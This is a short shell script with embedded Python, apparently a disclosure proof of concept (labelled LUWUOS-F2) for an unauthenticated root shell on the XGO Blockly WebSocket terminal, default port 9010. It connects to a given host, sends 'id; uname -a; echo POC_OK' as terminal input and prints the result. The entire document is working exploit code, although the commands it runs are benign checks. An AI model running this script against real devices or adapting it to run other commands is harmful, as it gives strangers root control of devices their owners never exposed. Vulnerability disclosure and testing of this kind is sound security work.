#!/bin/sh
# LUWUOS-F2 - unauthenticated root shell over the XGO Blockly WebSocket terminal.
# Requires: python3 with the "websockets" package (pip install websockets).
# Usage: ./poc.sh <host> [port]        default port: 9010
set -e
HOST="${1:?usage: ./poc.sh <host> [port]}"
PORT="${2:-9010}"

python3 - "$HOST" "$PORT" <<'PY'
import asyncio, json, sys, websockets

host, port = sys.argv[1], sys.argv[2]

async def main():
    uri = "ws://%s:%s" % (host, port)
    async with websockets.connect(uri) as ws:
        await ws.send(json.dumps({"type": "input", "data": "id; uname -a; echo POC_OK\n"}))
        out = ""
        try:
            for _ in range(12):
                msg = json.loads(await asyncio.wait_for(ws.recv(), timeout=2))
                out += msg.get("data", "")
                if "POC_OK" in out and out.count("POC_OK") >= 2:
                    break
        except asyncio.TimeoutError:
            pass
        print(out)

asyncio.run(main())
PY
